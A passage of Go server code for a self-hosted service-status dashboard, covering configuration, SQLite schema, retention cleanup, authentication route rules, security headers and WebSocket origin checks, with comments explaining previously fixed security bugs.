// Package main is the entry point for the Lantern status dashboard server.
// It provides a lightweight HTTP API for recording and querying service health
// events and diagnostic runs, backed by a SQLite database.
package main

import (
	"context"
	"database/sql"
	"encoding/json"
	"errors"
	"log"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"

	"bytes"
	"compress/gzip"
	"encoding/csv"
	"fmt"
	"html"
	"io"
	"sync"
	"unicode/utf8"

	"github.com/gorilla/mux"
	"github.com/gorilla/websocket"
	"github.com/rs/cors"
	_ "modernc.org/sqlite"
)

const version = "0.72.0"

// validStatuses is the set of accepted status values for a service event.
var validStatuses = map[string]bool{
	"up":       true,
	"down":     true,
	"degraded": true,
	"unknown":  true,
}

// ---------------------------------------------------------------------------
// Configuration
// ---------------------------------------------------------------------------

// Config holds runtime configuration sourced from environment variables.
type Config struct {
	Port            string // LANTERN_PORT, default "7654"
	DBPath          string // LANTERN_DB_PATH, default "/data/lantern.db"
	RetentionDays   int    // LANTERN_RETENTION_DAYS, default 30
	AuthEnabled     bool   // true when LANTERN_AUTH_USER is non-empty
	AuthUser        string // LANTERN_AUTH_USER
	AuthPass        string // LANTERN_AUTH_PASS
	AuthToken       string // LANTERN_AUTH_TOKEN — admin-wide bearer token
	StaleHours      int
	WebhookURL      string
	DemoMode        bool
	WebhookDiscord  string
	WebhookTelegram string
	WebhookGotify   string
	WebhookGeneric  string
	// DockerDiscovery enables the native container poller. On by default:
	// if the socket is mounted, Lantern should just work.
	DockerDiscovery bool // LANTERN_DOCKER_DISCOVERY, default true
	// DockerPollSeconds is how often the daemon is polled, floored at 10.
	DockerPollSeconds int // LANTERN_DOCKER_POLL_SECONDS, default 60

	// CertWarnDays and CertCriticalDays bound TLS certificate expiry
	// reporting for HTTPS monitors. Warning annotates the check message;
	// critical additionally degrades the service, on the grounds that a
	// certificate days from expiry is an outage with a scheduled start time.
	CertWarnDays     int // LANTERN_CERT_WARN_DAYS, default 30
	CertCriticalDays int // LANTERN_CERT_CRITICAL_DAYS, default 7
}

// loadConfig reads configuration from environment variables and applies defaults.
func loadConfig() *Config {
	cfg := &Config{
		Port:            getEnv("LANTERN_PORT", "7654"),
		DBPath:          getEnv("LANTERN_DB_PATH", "/data/lantern.db"),
		RetentionDays:   getEnvInt("LANTERN_RETENTION_DAYS", 30),
		AuthUser:        os.Getenv("LANTERN_AUTH_USER"),
		AuthPass:        os.Getenv("LANTERN_AUTH_PASS"),
		AuthToken:       os.Getenv("LANTERN_AUTH_TOKEN"),
		StaleHours:      getEnvInt("LANTERN_STALE_HOURS", 24),
		WebhookURL:      os.Getenv("LANTERN_WEBHOOK_URL"),
		DemoMode:        os.Getenv("LANTERN_DEMO") == "true",
		WebhookDiscord:  os.Getenv("LANTERN_WEBHOOK_DISCORD"),
		WebhookTelegram: os.Getenv("LANTERN_WEBHOOK_TELEGRAM"),
		WebhookGotify:   os.Getenv("LANTERN_WEBHOOK_GOTIFY"),
		WebhookGeneric:  os.Getenv("LANTERN_WEBHOOK_GENERIC"),

		// Only the literal "false" disables discovery, so an unset or
		// misspelled value leaves the dashboard working rather than silent.
		DockerDiscovery:   os.Getenv("LANTERN_DOCKER_DISCOVERY") != "false",
		DockerPollSeconds: getEnvInt("LANTERN_DOCKER_POLL_SECONDS", 60),

		CertWarnDays:     getEnvInt("LANTERN_CERT_WARN_DAYS", 30),
		CertCriticalDays: getEnvInt("LANTERN_CERT_CRITICAL_DAYS", 7),
	}
	// Auth is enabled implicitly when a username is configured — but a
	// username on its own is not a credential. subtle.ConstantTimeCompare
	// returns 1 for two empty slices, so LANTERN_AUTH_USER without
	// LANTERN_AUTH_PASS used to accept an empty password and hand the caller
	// the owner role, on an install whose startup line said auth=true. Refuse
	// to boot rather than serve a gate that opens for anyone who guesses the
	// (usually documented) username.
	if cfg.AuthUser != "" && cfg.AuthPass == "" {
		log.Fatalf("LANTERN_AUTH_USER is set without LANTERN_AUTH_PASS: refusing to start, " +
			"because a blank password would authenticate any caller as owner. " +
			"Set LANTERN_AUTH_PASS, or unset LANTERN_AUTH_USER to run without the env credential.")
	}
	cfg.AuthEnabled = cfg.AuthUser != "" && cfg.AuthPass != ""

	// A retention window of zero deletes every row on the next hourly sweep —
	// "0 means keep forever" is a common enough assumption that this arrived
	// as silent, total data loss. Negative values produce an invalid SQLite
	// modifier, which silently disables retention instead.
	if cfg.RetentionDays < 1 {
		log.Printf("LANTERN_RETENTION_DAYS=%d is not a usable window (it would erase all history); using 30",
			cfg.RetentionDays)
		cfg.RetentionDays = 30
	}

	// Floor the interval so a typo (or 0) cannot hammer the Docker daemon.
	if cfg.DockerPollSeconds < 10 {
		cfg.DockerPollSeconds = 10
	}

	// A critical threshold above the warning one would mean a certificate went
	// critical before it ever warned. Clamp rather than reject, so a bad pair
	// degrades to "both thresholds are the warning one" instead of refusing to
	// boot over a monitoring nicety.
	if cfg.CertWarnDays < 0 {
		cfg.CertWarnDays = 0
	}
	if cfg.CertCriticalDays < 0 {
		cfg.CertCriticalDays = 0
	}
	if cfg.CertCriticalDays > cfg.CertWarnDays {
		log.Printf("config: LANTERN_CERT_CRITICAL_DAYS (%d) exceeds LANTERN_CERT_WARN_DAYS (%d); using %d for both",
			cfg.CertCriticalDays, cfg.CertWarnDays, cfg.CertWarnDays)
		cfg.CertCriticalDays = cfg.CertWarnDays
	}

	// Mirrored into package state so the read paths that classify a stored
	// expiry date do not each have to be threaded a *Config.
	certWarnDays = cfg.CertWarnDays
	certCriticalDays = cfg.CertCriticalDays

	return cfg
}

// getEnv returns the value of the named env var, or fallback if unset/empty.
func getEnv(key, fallback string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return fallback
}

// getEnvInt returns the integer value of the named env var, or fallback.
func getEnvInt(key string, fallback int) int {
	if v := os.Getenv(key); v != "" {
		if n, err := strconv.Atoi(v); err == nil {
			return n
		}
	}
	return fallback
}

// ---------------------------------------------------------------------------
// Database initialisation
// ---------------------------------------------------------------------------

// initDB opens (or creates) the SQLite database, applies the schema, and
// performs the first retention-cleanup pass.
func initDB(cfg *Config) *sql.DB {
	// _pragma=busy_timeout(5000) is applied by the driver to every pooled
	// connection as it's opened, so concurrent writers wait up to 5s for the
	// SQLite write lock instead of failing immediately with SQLITE_BUSY.
	dsn := cfg.DBPath
	if strings.Contains(dsn, "?") {
		dsn += "&_pragma=busy_timeout(5000)"
	} else {
		dsn += "?_pragma=busy_timeout(5000)"
	}
	db, err := sql.Open("sqlite", dsn)
	if err != nil {
		log.Fatalf("failed to open database at %s: %v", cfg.DBPath, err)
	}

	// SQLite is one file with one writer. database/sql will otherwise open a
	// fresh connection for every concurrent query, so a single dashboard poll
	// across N services could open N connections that all then queue for the
	// same write lock — paying the cost of concurrency without the benefit.
	// A small pool plus WAL plus busy_timeout is the combination that behaves.
	//
	// The ceiling is above 1 deliberately: WAL lets readers run concurrently
	// with the writer, and several code paths hold one connection open while
	// issuing another query, so a pool of one would deadlock them.
	db.SetMaxOpenConns(8)
	db.SetMaxIdleConns(4)
	db.SetConnMaxLifetime(time.Hour)

	// Ensure WAL mode for better concurrent read performance. journal_mode is
	// persisted in the database file header, so this only needs to run once
	// regardless of which pooled connection executes it.
	if _, err := db.Exec("PRAGMA journal_mode=WAL;"); err != nil {
		log.Printf("warning: could not enable WAL mode: %v", err)
	}

	schema := `
CREATE TABLE IF NOT EXISTS status_events (
    id           INTEGER PRIMARY KEY AUTOINCREMENT,
    service_name TEXT    NOT NULL,
    status       TEXT    NOT NULL,
    message      TEXT,
    timestamp    DATETIME NOT NULL,
    created_at   DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE INDEX IF NOT EXISTS idx_status_service
    ON status_events(service_name, timestamp DESC);

CREATE INDEX IF NOT EXISTS idx_status_events_service_id
    ON status_events(service_name, id DESC);

CREATE INDEX IF NOT EXISTS idx_status_events_service_ts
    ON status_events(service_name, timestamp ASC);

CREATE INDEX IF NOT EXISTS idx_status_svc_time
    ON status_events(service_name, timestamp DESC, id DESC);

CREATE TABLE IF NOT EXISTS diagnostic_runs (
    id           INTEGER PRIMARY KEY AUTOINCREMENT,
    service_name TEXT    NOT NULL,
    title        TEXT    NOT NULL,
    content      TEXT    NOT NULL,
    timestamp    DATETIME NOT NULL,
    created_at   DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE INDEX IF NOT EXISTS idx_diag_service
    ON diagnostic_runs(service_name, timestamp DESC);

CREATE TABLE IF NOT EXISTS service_maintenance (
    service_name TEXT PRIMARY KEY,
    enabled      INTEGER NOT NULL DEFAULT 0,
    note         TEXT,
    updated_at   DATETIME
);

CREATE TABLE IF NOT EXISTS maintenance_windows (
    id           INTEGER PRIMARY KEY AUTOINCREMENT,
    service_name TEXT NOT NULL,
    started_at   DATETIME NOT NULL,
    ended_at     DATETIME,
    note         TEXT
);

CREATE INDEX IF NOT EXISTS idx_maint_windows_service
    ON maintenance_windows(service_name, started_at);

CREATE TABLE IF NOT EXISTS api_tokens (
    token TEXT PRIMARY KEY,
    service_name TEXT NOT NULL,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS webhook_configs (
    channel    TEXT PRIMARY KEY,
    url        TEXT NOT NULL,
    updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS service_groups (
    service_name TEXT PRIMARY KEY,
    group_name   TEXT NOT NULL DEFAULT '',
    updated_at   DATETIME DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS webhook_deliveries (
    id           INTEGER PRIMARY KEY AUTOINCREMENT,
    channel      TEXT    NOT NULL,
    service_name TEXT    NOT NULL,
    old_status   TEXT,
    new_status   TEXT,
    success      INTEGER NOT NULL DEFAULT 0,
    http_status  INTEGER,
    error        TEXT,
    created_at   DATETIME NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_webhook_deliveries_created
    ON webhook_deliveries(created_at DESC);

CREATE TABLE IF NOT EXISTS active_monitors (
    service_name     TEXT PRIMARY KEY,
    monitor_type     TEXT NOT NULL,
    target           TEXT NOT NULL,
    interval_seconds INTEGER NOT NULL DEFAULT 60,
    enabled          INTEGER NOT NULL DEFAULT 1,
    last_checked_at  DATETIME,
    created_at       DATETIME DEFAULT CURRENT_TIMESTAMP,
    updated_at       DATETIME DEFAULT CURRENT_TIMESTAMP
);

-- admin_audit_log outlives whatever it names — deleting a service or
-- rotating a token must not erase the record that it happened. It has no
-- foreign key and is deliberately absent from serviceScopedTables.
CREATE TABLE IF NOT EXISTS admin_audit_log (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    actor      TEXT    NOT NULL,
    action     TEXT    NOT NULL,
    target     TEXT    NOT NULL DEFAULT '',
    detail     TEXT,
    success    INTEGER NOT NULL DEFAULT 1,
    ip         TEXT    NOT NULL DEFAULT '',
    created_at DATETIME NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_admin_audit_log_created
    ON admin_audit_log(created_at DESC);
`
	if _, err := db.Exec(schema); err != nil {
		log.Fatalf("failed to apply schema: %v", err)
	}

	// Banners and per-service alert routing (see features.go).
	if _, err := db.Exec(featureSchema); err != nil {
		log.Fatalf("failed to apply feature schema: %v", err)
	}

	// Quiet-hours notification schedule and its digest queue (see notifications.go).
	if _, err := db.Exec(notificationScheduleSchema); err != nil {
		log.Fatalf("failed to apply notification schedule schema: %v", err)
	}

	// Status page branding (see branding.go).
	if _, err := db.Exec(brandingSchema); err != nil {
		log.Fatalf("failed to apply branding schema: %v", err)
	}
	// Prime the CSP's img-src allowance from the stored logo, so a configured
	// logo loads on the first request after a restart rather than only after
	// the next branding save.
	setBrandingLogoOrigin(getStatusPageBranding(db).LogoURL)

	// Additive column migrations. Each is a no-op on every boot after the
	// first, so the expected error is "duplicate column name" — see
	// applyMigration, which tells that apart from a real failure.
	applyMigration(db, "ALTER TABLE webhook_configs ADD COLUMN updated_at DATETIME DEFAULT CURRENT_TIMESTAMP;")
	applyMigration(db, "ALTER TABLE active_monitors ADD COLUMN cert_expiry_at DATETIME;")
	applyMigration(db, "ALTER TABLE status_events ADD COLUMN latency_ms INTEGER DEFAULT 0;")
	applyMigration(db, "ALTER TABLE active_monitors ADD COLUMN body_pattern TEXT;")
	applyMigration(db, "ALTER TABLE active_monitors ADD COLUMN json_path TEXT;")
	applyMigration(db, "ALTER TABLE active_monitors ADD COLUMN json_expect TEXT;")
	// api_tokens predates any way to manage tokens from the UI: rows were
	// inserted by hand, so they have no id to address them by, no label to
	// tell them apart, and no record of use. See tokens.go.
	applyMigration(db, "ALTER TABLE api_tokens ADD COLUMN token_id TEXT;")
	applyMigration(db, "ALTER TABLE api_tokens ADD COLUMN label TEXT;")
	applyMigration(db, "ALTER TABLE api_tokens ADD COLUMN last_used_at DATETIME;")
	backfillTokenIDs(db)

	// Parent/child alert suppression (see dependencies.go).
	if _, err := db.Exec(dependencySchema); err != nil {
		log.Fatalf("failed to apply dependency schema: %v", err)
	}

	// Hourly folded history, so retention stops being a hard forget
	// (see rollup.go).
	if _, err := db.Exec(rollupSchema); err != nil {
		log.Fatalf("failed to apply rollup schema: %v", err)
	}

	// Two-factor enrolment (see totp.go).
	if _, err := db.Exec(totpSchema); err != nil {
		log.Fatalf("failed to apply totp schema: %v", err)
	}

	// Admin credentials, sessions, and the env bootstrap (see auth.go).
	initAuth(db, cfg)

	// Run an initial cleanup so stale rows are gone immediately on startup.
	cleanupRetention(db, cfg)

	if cfg.DemoMode {
		seedDemoData(db)
	}

	return db
}

// applyMigration runs an additive schema change that is expected to be a no-op
// on every boot after the first.
//
// These used to be `_, _ = db.Exec(...)`, which discarded the outcome entirely:
// a genuine failure — a locked database, a corrupt file, a typo in a future
// migration — was indistinguishable from the duplicate-column no-op, and the
// column would simply be missing with nothing logged.
func applyMigration(db *sql.DB, stmt string) {
	if _, err := db.Exec(stmt); err != nil {
		if strings.Contains(strings.ToLower(err.Error()), "duplicate column name") {
			return
		}
		log.Printf("schema migration failed: %v (statement: %s)", err, stmt)
	}
}

// cleanupRetention deletes rows older than RetentionDays from both tables,
// after folding what it is about to delete into hourly rollups.
//
// The order matters and the two must not be separated: rollupBefore reads the
// same window the DELETE then removes, so anything between them would be
// history that is gone from both tables. See rollup.go.
func cleanupRetention(db *sql.DB, cfg *Config) {
	cutoffTime := time.Now().UTC().AddDate(0, 0, -cfg.RetentionDays)
	if err := rollupBefore(db, cutoffTime); err != nil {
		// Deliberately fatal to the pass, not just logged: deleting raw events
		// whose rollup failed is the one way to lose history irrecoverably.
		log.Printf("retention: rollup failed, skipping this pass so no history is deleted: %v", err)
		purgeExpiredSessions(db)
		return
	}

	cutoff := strconv.Itoa(cfg.RetentionDays)
	queries := []string{
		"DELETE FROM status_events   WHERE timestamp < datetime('now', '-" + cutoff + " days');",
		"DELETE FROM diagnostic_runs WHERE timestamp < datetime('now', '-" + cutoff + " days');",
		// Only prune completed windows (ended_at set); a still-active
		// window (ended_at IS NULL) must never be deleted regardless of
		// how long ago it started.
		"DELETE FROM maintenance_windows WHERE ended_at IS NOT NULL AND ended_at < datetime('now', '-" + cutoff + " days');",
	}
	for _, q := range queries {
		if _, err := db.Exec(q); err != nil {
			log.Printf("retention cleanup error: %v", err)
		}
	}
	// The rollups are cheap but not free, so they have a horizon of their own.
	purgeRollupsBefore(db, time.Now().UTC().AddDate(0, 0, -rollupRetentionDays))

	// Sessions expire on their own 30-day TTL rather than RetentionDays, but
	// they ride the same janitor so there is only one scheduled sweep.
	purgeExpiredSessions(db)
}

// runRetentionCleanup runs cleanupRetention every hour in the background.
func runRetentionCleanup(db *sql.DB, cfg *Config) {
	ticker := time.NewTicker(time.Hour)
	defer ticker.Stop()
	for range ticker.C {
		cleanupRetention(db, cfg)
		log.Printf("retention cleanup complete (keeping %d days)", cfg.RetentionDays)
	}
}

// ---------------------------------------------------------------------------
// Middleware
// ---------------------------------------------------------------------------

// contextKey is a private type for context values so Lantern's keys can
// never collide with keys set by other packages using plain strings.
type contextKey string

const (
	scopedServiceKey contextKey = "scoped_service"
	isAdminKey       contextKey = "is_admin"
)

// isProtectedEndpoint reports whether a request targets a mutating or
// administrative route that should require authentication once one is
// configured (LANTERN_AUTH_TOKEN or LANTERN_AUTH_USER). Everything else —
// dashboard reads like /api/services, /api/groups, uptime/strip/incidents,
// webhook config reads — stays open, matching LANTERN_AUTH_TOKEN's documented
// purpose of securing writes rather than gating the whole read surface.
func isProtectedEndpoint(r *http.Request) bool {
	path := r.URL.Path
	method := r.Method

	// All Docker control endpoints, including reads (status/logs expose
	// container internals and log content).
	if strings.Contains(path, "/docker/") {
		return true
	}

	// /api/services/{name}/metadata returns the same class of container
	// internals the /docker/ guard above exists for — image and tag, internal
	// IP, network name, published ports, host mount paths. It was left open,
	// so on a token-mode install those were anonymous. (The public status page
	// deliberately does not route it — see the note in setupRoutes.)
	if strings.HasSuffix(path, "/metadata") {
		return true
	}

	// The cross-service activity feed carries every service name and every
	// check message, which for an HTTP monitor embeds the internal hostnames
	// and addresses it probed.
	if path == "/api/activity" {
		return true
	}

	// A caller's own sessions: which devices hold one, from which IP, and the
	// power to end any of them. Anonymous on a token-mode install would mean
	// anyone could sign the operator out of everything.
	if strings.HasPrefix(path, "/api/auth/sessions") {
		return true
	}

	// Two-factor enrolment. Anonymous access here would let a passer-by on a
	// token-mode install add their own second factor to the operator's login.
	if strings.HasPrefix(path, "/api/auth/totp") {
		return true
	}

	switch {
	// Credential management. Omitted here originally, which let an anonymous
	// caller PUT /api/auth/credentials on a token-mode deployment, perform
	// "first-time setup", and walk away with an admin session cookie.
	case path == "/api/auth/credentials":
		return true
	// A full database snapshot: credential hash, session hashes, per-service
	// API tokens, and webhook URLs. Never a read that should be open.
	case path == "/api/backup":
		return true
	// Reads back the configured webhook URLs in full. A Discord webhook URL
	// and a Telegram bot URL *are* the credential, so this GET leaks secrets.
	// Prefix, not equality: /api/webhooks/deliveries sits under here too, and
	// its `error` column records why a delivery failed.
	case strings.HasPrefix(path, "/api/webhooks") && method == http.MethodGet:
		return true
	// The export describes the whole installation and can optionally carry
	// webhook URLs; the import rewrites it. Both are administrative.
	case strings.HasPrefix(path, "/api/config/"):
		return true
	// Publishing or dismissing an announcement speaks for the operator.
	// Reading one stays open — that is the point of a status banner.
	case path == "/api/banner" && method != http.MethodGet:
		return true
	case strings.HasSuffix(path, "/alerts") && method != http.MethodGet:
		return true
	case path == "/api/status" && method == http.MethodPost:
		return true
	case path == "/api/diagnostics" && method == http.MethodPost:
		return true
	case path == "/api/webhooks" && (method == http.MethodPut || method == http.MethodPost):
		return true
	case path == "/api/webhooks/test" && method == http.MethodPost:
		return true
	case strings.HasSuffix(path, "/group") && method != http.MethodGet:
		return true
	case strings.HasSuffix(path, "/maintenance") && method != http.MethodGet:
		return true
	// A global (not per-service) schedule affecting every service's
	// notifications. Reading it is harmless; changing it is administrative.
	case path == "/api/notifications/schedule" && method != http.MethodGet:
		return true
	// Global status-page branding (name/logo/accent color). Reading it is
	// the whole point — it is shown to every visitor; changing it isn't.
	case path == "/api/branding" && method != http.MethodGet:
		return true
	case strings.HasSuffix(path, "/monitor") && method != http.MethodGet:
		return true
	// Setting a parent changes which alerts get suppressed, so it is an
	// alerting control like /alerts and /monitor. Reading the graph stays
	// open, same as reading a group.
	case strings.HasSuffix(path, "/dependency") && method != http.MethodGet:
		return true
	case strings.HasSuffix(path, "/check") && method == http.MethodPost:
		return true
	// Covers DELETE /api/services/{name}. Destructive and irreversible, so
	// it sits behind the token whenever one is configured.
	case strings.HasPrefix(path, "/api/services/") && method == http.MethodDelete:
		return true
	// The admin action audit log: who logged in, changed credentials,
	// deleted a service, edited a monitor, and so on. As sensitive a read as
	// /api/backup for the same reason — it names every admin action taken.
	case strings.HasPrefix(path, "/api/admin/"):
		return true
	}
	return false
}

// isAdminOnlyEndpoint reports whether a request must be authenticated as a
// full admin — a session, Basic Auth, or the admin-wide bearer token — even
// though isProtectedEndpoint would also let a per-service scoped API token
// through. These routes reach beyond the one service a scoped token is
// meant to speak for: they read or rewrite the admin credential, every
// webhook URL, a full database snapshot, the whole installation's config,
// or the admin action audit trail. A token scoped to service A must never
// authenticate against any of them, so authMiddleware checks this before
// honoring a scoped token's Bearer credential.
func isAdminOnlyEndpoint(r *http.Request) bool {
	path := r.URL.Path
	switch {
	case path == "/api/auth/credentials":
		return true
	case path == "/api/backup":
		return true
	// Prefix, not the two exact paths it used to list: /api/webhooks/deliveries
	// was reachable by a viewer and by any scoped service token, and its
	// `error` column is written from the delivery failure — which, before
	// redactURLError, was the webhook URL in full.
	case strings.HasPrefix(path, "/api/webhooks"):
		return true
	case strings.HasPrefix(path, "/api/config/"):
		return true
	case strings.HasPrefix(path, "/api/admin/"):
		return true
	// The quiet-hours schedule is global, not per-service — a token scoped
	// to one service has no legitimate reason to change when every
	// service's notifications go quiet.
	case path == "/api/notifications/schedule":
		return true
	// Global branding, same reasoning: one service's token has no business
	// renaming or re-logoing the entire installation.
	case path == "/api/branding":
		return true
	}
	return false
}

// securityHeadersMiddleware sets the response headers a browser needs in order
// to defend the dashboard on its own.
//
// The CSP has to carry 'unsafe-inline' for scripts and styles: the dashboard
// ships as a single self-contained index.html with its CSS and JS inline, so a
// nonce-based policy would mean restructuring the whole page. The directives
// that still earn their place are default-src and connect-src — nothing can be
// loaded from, or sent to, another origin, which is what turns a script
// injection into a much smaller problem — plus frame-ancestors.
//
// frame-ancestors is 'self' rather than 'none' so the dashboard can still be
// embedded in an iframe on its own origin. Embedding it from a different
// origin — another homepage app on a different port, say — is blocked; set
// LANTERN_FRAME_ANCESTORS to a space-separated source list to allow it.
var frameAncestors = func() string {
	if v := strings.TrimSpace(os.Getenv("LANTERN_FRAME_ANCESTORS")); v != "" {
		return v
	}
	return "'self'"
}()

func securityHeadersMiddleware(next http.Handler) http.Handler {
	cspFor := func(imgExtra string) string {
		img := "img-src 'self' data:"
		if imgExtra != "" {
			img += " " + imgExtra
		}
		return "default-src 'self'; " +
			"script-src 'self' 'unsafe-inline'; " +
			"style-src 'self' 'unsafe-inline'; " +
			img + "; " +
			"connect-src 'self'; " +
			"base-uri 'self'; " +
			"form-action 'self'; " +
			"frame-ancestors " + frameAncestors
	}

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h := w.Header()
		h.Set("X-Content-Type-Options", "nosniff")
		h.Set("Referrer-Policy", "strict-origin-when-cross-origin")
		// img-src is 'self' plus, at most, the single origin of a configured
		// branding logo. Without this the header the operator just configured
		// would be blocked by our own CSP; with a blanket "https:" instead,
		// every install would allow every image host to support a feature
		// most installs never turn on.
		h.Set("Content-Security-Policy", cspFor(brandingLogoOrigin()))
		if frameAncestors == "'self'" {
			// The pre-CSP equivalent, for anything that does not read
			// frame-ancestors. Omitted when an explicit list is configured,
			// since X-Frame-Options cannot express one.
			h.Set("X-Frame-Options", "SAMEORIGIN")
		}
		next.ServeHTTP(w, r)
	})
}

// jsonMiddleware sets the Content-Type header to application/json.
func jsonMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		next.ServeHTTP(w, r)
	})
}

// ---------------------------------------------------------------------------
// Request / Response types
// ---------------------------------------------------------------------------

// StatusEventRequest is the payload accepted by POST /api/status.
type StatusEventRequest struct {
	ServiceName string `json:"service_name"`
	Status      string `json:"status"`
	Message     string `json:"message"`
	Timestamp   string `json:"timestamp"` // RFC 3339; optional, defaults to now
	GroupName   string `json:"group_name,omitempty"`
	// Maintenance is an optional convenience: when present, toggles
	// service_maintenance in the same call as the status push, so a client
	// doesn't need a separate PUT /maintenance request. Omitted (nil)
	// leaves the current maintenance state untouched.
	Maintenance *bool `json:"maintenance,omitempty"`
	// LatencyMs is how long the reporter's own check took, in milliseconds.
	// Optional: omitted (nil) or negative values are recorded as 0.
	LatencyMs *int64 `json:"latency_ms,omitempty"`
}

// ServiceSummary is a single item returned by GET /api/services.

type ServiceSummary struct {
	ServiceName   string          `json:"service_name"`
	Status        string          `json:"status"`
	Message       string          `json:"message"`
	Timestamp     string          `json:"timestamp"`
	LastSeen      string          `json:"last_seen"`
	Stale         bool            `json:"stale"`
	Maintenance   bool            `json:"maintenance"`
	GroupName     string          `json:"group_name"`
	Uptime7d      float64         `json:"uptime_7d"`
	Uptime30d     float64         `json:"uptime_30d"`
	UptimePercent float64         `json:"uptime_percent"`
	History       []HeartbeatBeat `json:"history"`
	// MonitorType is "" for push-based services, or "http"/"tcp"/"ping" when
	// Lantern is actively checking this service itself (Phase 2).
	MonitorType string `json:"monitor_type"`
	// Source is where this service's status comes from: "monitor", "docker"
	// or "host". Derived, not stored — see serviceSource in docker.go.
	Source string `json:"source"`
}

// StatusEvent is a single history entry returned by GET /api/services/{name}/history.
type StatusEvent struct {
	ID        int64  `json:"id"`
	Status    string `json:"status"`
	Message   string `json:"message"`
	Timestamp string `json:"timestamp"`
	// LatencyMs is how long the check took. The column has existed on
	// status_events since the heartbeat work, but this endpoint never
	// selected it, so history was silently latency-free.
	LatencyMs int64 `json:"latency_ms"`
}

// HeartbeatBeat is one entry in a service's live heartbeat bar: either a
// real status check or a left-padding placeholder (Status == "empty") used
// to keep the bar a fixed length for services with fewer than the requested
// number of recorded checks.
type HeartbeatBeat struct {
	Status    string `json:"status"`
	Timestamp string `json:"timestamp"`
	Msg       string `json:"msg"`
	// LatencyMs is how long the check itself took, in milliseconds. 0 for
	// "empty" padding beats and for any event whose source did not report one.
	LatencyMs int64 `json:"latency_ms"`
}

// ServiceHistoryResponse wraps the history list returned for a service.
type ServiceHistoryResponse struct {
	ServiceName string        `json:"service_name"`
	Events      []StatusEvent `json:"events"`
}

// DiagnosticRunRequest is the payload accepted by POST /api/diagnostics.
type DiagnosticRunRequest struct {
	ServiceName string `json:"service_name"`
	Title       string `json:"title"`
	Content     string `json:"content"`
	Timestamp   string `json:"timestamp"` // RFC 3339; optional
}

// DiagnosticRunSummary is a list item returned by GET /api/diagnostics (no content).
type DiagnosticRunSummary struct {
	ID          int64  `json:"id"`
	ServiceName string `json:"service_name"`
	Title       string `json:"title"`
	Timestamp   string `json:"timestamp"`
	CreatedAt   string `json:"created_at"`
}

// DiagnosticRunDetail includes the full content field.
type DiagnosticRunDetail struct {
	DiagnosticRunSummary
	Content string `json:"content"`
}

// ---------------------------------------------------------------------------
// Real-time WebSocket hub
// ---------------------------------------------------------------------------

// wsClient wraps one connected WebSocket with a buffered outbound queue so a
// slow reader can never block the broadcaster.
type wsClient struct {
	conn *websocket.Conn
	send chan []byte
}

// wsHub tracks all connected clients and fans out broadcast messages to them.
type wsHub struct {
	mu      sync.RWMutex
	clients map[*wsClient]bool

	// public is the unauthenticated hub behind /api/public/ws, nil on the
	// public hub itself. Both sockets used to share one hub, so the session
	// gate on /ws bought nothing: an anonymous client could open
	// /api/public/ws and receive the identical broadcast. They are now
	// separate fan-out sets fed different payloads, which also means a field
	// added to the gated dashboard feed cannot leak onto the open one by
	// default — see wsPublicMessage.
	public *wsHub
}

func newWSHub() *wsHub {
	return &wsHub{
		clients: make(map[*wsClient]bool),
		public:  &wsHub{clients: make(map[*wsClient]bool)},
	}
}

func (h *wsHub) register(c *wsClient) {
	h.mu.Lock()
	h.clients[c] = true
	h.mu.Unlock()
}

func (h *wsHub) unregister(c *wsClient) {
	h.mu.Lock()
	if _, ok := h.clients[c]; ok {
		delete(h.clients, c)
		close(c.send)
	}
	h.mu.Unlock()
}

// broadcast fans msg out to every connected client. Clients whose send
// buffer is full are skipped rather than blocking the broadcaster — a stuck
// client should never slow down or stall status ingestion.
func (h *wsHub) broadcast(msg []byte) {
	h.mu.RLock()
	defer h.mu.RUnlock()
	for c := range h.clients {
		select {
		case c.send <- msg:
		default:
			log.Printf("ws: client send buffer full, dropping message")
		}
	}
}

// wsExtraAllowedOrigins is an optional explicit allowlist from
// LANTERN_WS_ALLOWED_ORIGINS (comma-separated, e.g.
// "https://status.example.com,https://dash.example.com"). Empty — the default —
// means same-host handshakes only.
var wsExtraAllowedOrigins = func() map[string]bool {
	out := map[string]bool{}
	for _, o := range strings.Split(os.Getenv("LANTERN_WS_ALLOWED_ORIGINS"), ",") {
		if o = strings.ToLower(strings.TrimSpace(o)); o != "" {
			out[o] = true
		}
	}
	return out
}()

// wsOriginAllowed decides whether to accept a WebSocket handshake.
//
// This used to return true unconditionally, which let any website on the
// internet open a socket to a visitor's Lantern and read their live service
// feed. SameSite=Strict covers the session-cookie path, but says nothing about
// the default no-auth deployment, which is the common one.
//
// A missing Origin header is allowed: browsers always send one on a WebSocket
// handshake, so an absent header means a non-browser client — curl, a script,
// a CI job — which is not what cross-site request forgery is about.
func wsOriginAllowed(r *http.Request) bool {
	origin := r.Header.Get("Origin")
	if origin == "" {
		return true
	}
	u, err := url.Parse(origin)
	if err != nil {
		return false
	}
	if strings.EqualFold(u.Host, r.Host) {
		return true
	}
	return wsExtraAllowedOrigins[strings.ToLower(origin)]
}

var wsUpgrader = websocket.Upgrader{
	ReadBufferSize:  1024,
	WriteBufferSize: 1024,
	CheckOrigin:     wsOriginAllowed,
}

const (
	wsWriteWait  = 10 * time.Second
	wsPongWait   = 60 * time.Second
	wsPingPeriod = (wsPongWait * 9) / 10
)

func (c *wsClient) writePump() {
	ticker := time.NewTicker(wsPingPeriod)
	defer func() {
		ticker.Stop()
		c.conn.Close()
	}()
	for {
		select {
		case msg, ok := <-c.send:
			c.conn.SetWriteDeadline(time.Now().Add(wsWriteWait))
			if !ok {
				c.conn.WriteMessage(websocket.CloseMessage, []byte{})
				return
			}
			if err := c.conn.WriteMessage(websocket.TextMessage, msg); err != nil {
				return
			}
